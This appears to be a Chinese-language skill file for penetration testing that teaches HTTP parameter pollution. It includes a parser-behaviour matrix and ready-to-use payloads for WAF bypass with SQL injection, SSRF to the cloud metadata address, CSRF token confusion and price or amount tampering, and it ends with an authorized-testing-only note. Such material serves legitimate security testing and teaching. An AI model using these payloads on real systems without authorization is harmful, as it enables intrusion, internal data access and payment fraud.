---
name: http-parameter-pollution
description: >-
  HTTP 参数污染——过滤器与应用层对哪个值生效判断不一致时用。
category: web
layer: technique
tags: [technique, web, http, parameter, pollution]
---

# 技能：HTTP 参数污染（HPP）

> **加载判据**：建模**完整请求路径**：浏览器 → CDN/WAF → 反向代理 → 应用框架 → 业务代码。
## 0. 快速上手

**假设**：**安全检查**读取参数的一个实例，而**动作**读取另一个实例。

### 首选 payload

```text
id=1&id=2
id=1&id=1%20OR%201=1
url=https://legit.example&id=https://evil.example
amount=1&amount=9999
csrf=TOKEN_A&csrf=TOKEN_B
user=alice&user=admin
```

### 请求体变体（POST 重复测试）

```text
application/x-www-form-urlencoded
id=1&id=2

multipart/form-data
------boundary
Content-Disposition: form-data; name="id"
1
------boundary
Content-Disposition: form-data; name="id"
2
```

### 快速方法论

1. 使用基线 `a=1&a=2` 指纹识别**前端**技术栈（CDN/WAF）与**源站**（语言/框架）。
2. 发送**两种**顺序：`a=1&a=2` 和 `a=2&a=1`（某些解析器对顺序敏感）。
3. 如果是 JSON：测试**重复 key** 和 Content-Type 混淆（见第 2 节）。
## 1. 服务器行为矩阵

典型默认值 —— **务必确认**；中间件和自定义解析器会覆盖这些行为。

| 技术 | 行为 | 示例：`a=1&a=2` |
|---|---|---|
| PHP / Apache（`$_GET`） | 取最后一次出现 | `a=2` |
| ASP.NET / IIS | 通常用逗号拼接（全部） | `a=1,2` |
| JSP / Tomcat（servlet 参数） | 取第一次出现 | `a=1` |
| Python / Django（`QueryDict`） | 取最后一次出现 | `a=2` |
| Python / Flask（`request.args`） | 取第一次出现 | `a=1` |
| Node.js / Express（`req.query`） | 值组成的数组 | `a=['1','2']`（形态可能因解析器版本而异） |
| Perl / CGI | 取第一次出现 | `a=1` |
| Ruby / Rack（Rack::Utils） | 取最后一次出现 | `a=2` |
| Go `net/http`（`ParseQuery`） | 取第一次出现 | `a=1` |

**为何重要**：IIS 上的 WAF 可能看到 `1,2`，而 PHP 后端只收到 `2` —— 若代理做了规范化，情况则相反。
## 2. payload 模式

### 2.1 基础重复 key

```http
GET /api?q=safe&q=evil HTTP/1.1
```

### 2.2 数组风格（PHP / 某些框架）

```http
GET /api?id[]=1&id[]=2 HTTP/1.1
```

### 2.3 混合数组 + 标量

```http
GET /api?item[]=a&item=b HTTP/1.1
```

### 2.4 编码的与号（解析器差异）

```text
# 值中的字面 & 与新键值对 —— 取决于解码器
param=value1%26other=value2
param=value1&other=value2
```

### 2.5 嵌套 / 方括号 key

```http
GET /api?user[name]=a&user[role]=user&user[role]=admin HTTP/1.1
```

### 2.6 JSON 重复 key

```json
{"test":"user","test":"admin"}
```

许多解析器保留**最后**一个 key；有些保留**第一个**。JavaScript 的 `JSON.parse` 保留最后一个重复 key。
## 3. 攻击场景

### 3.1 HPP + WAF 绕过

**模式**：WAF 检查**第一个**值；应用使用**最后一个**。

```text
id=1&id=1%20UNION%20SELECT%20...
```

还可以尝试：若网关对不同来源的合并方式不同，可把无害值放在 JSON 字段中，并在查询字符串中重复。

### 3.2 HPP + SSRF

**模式**：校验器读取**安全** URL；抓取器读取**内网/恶意** URL。

```text
url=https://allowed.cdn.example/&url=http://169.254.169.254/
```

确认是哪个组件（库还是应用）消费了哪一个实例。

### 3.3 HPP + CSRF

**模式**：复制反 CSRF token，使一份满足解析器 A，另一份满足解析器 B。

```text
csrf=LEGIT&csrf=IGNORED_OR_ALT
```

仅在**授权**的 CSRF 评估中使用，且要有明确的状态变更目标。

### 3.4 HPP + 业务逻辑（例如支付）

```text
amount=1&amount=5000
quantity=1&quantity=-1
price=9.99&price=0.01
```

配合**竞态条件**或**服务端舍入**以获得更高影响；仅靠 HPP 往往需要各层之间的解释分歧。
## 4. 工具

| 工具 | 用法 |
|---|---|
| **Burp Suite** | Repeater：在原始查询/请求体中重复 key；Param Miner / 扩展用于发现隐藏参数；对比响应以判断“取首”还是“取尾” |
| **OWASP ZAP** | 手动请求编辑器；自动扫描可能不会对 HPP 深度 fuzz —— 优先手动变体 |
| **自定义脚本** | 构造精确的原始 HTTP（保留顺序）—— 某些客户端会规范化重复项 |

**提示**：如果你能控制测试环境，在应用侧记录**原始**查询字符串；某些框架只暴露“胜出”的值，而日志会显示完整字符串。
## 5. 决策树

```text
                    +-------------------------+
                    | 同一请求中参数名重复    |
                    +------------+------------+
                                 |
              +------------------+------------------+
              |                                     |
       +------v------+                       +------v------+
       | 仅有单一    |                       | WAF / CDN / |
       | 应用层      |                       | 代理链      |
       +------+------+                       +------+------+
              |                                     |
    +---------v---------+                 +---------v---------+
    | 阅读框架文档      |                 | 逐跳映射：        |
    | 并测试            |                 | 取首/取尾/拼接/   |
    | a=1&a=2 与交换    |                 | 数组              |
    +---------+---------+                 +---------+---------+
              |                                     |
              +------------------+------------------+
                                 |
                          +------v------+
                          | 选择攻击    |
                          | 模板        |
                          +------+------+
                                 |
         +-----------+-----------+-----------+-----------+
         |           |           |           |           |
    +----v----+ +----v----+ +----v----+ +----v----+ +----v----+
    | WAF vs  | | SSRF    | | CSRF    | | 逻辑    | | JSON    |
    | 应用    | | URL     | | token   | | 数值    | | 重复 key|
    | 取值    | | 分裂    | | 混淆    | | 字段    | | 解析器  |
    +---------+ +---------+ +---------+ +---------+ +---------+
```**安全与范围**：HPP 测试可能改变服务器状态（支付、账户设置）。仅在**明确授权**的地方运行，使用限定范围的账户，并在发起高影响请求前记录解析器行为。
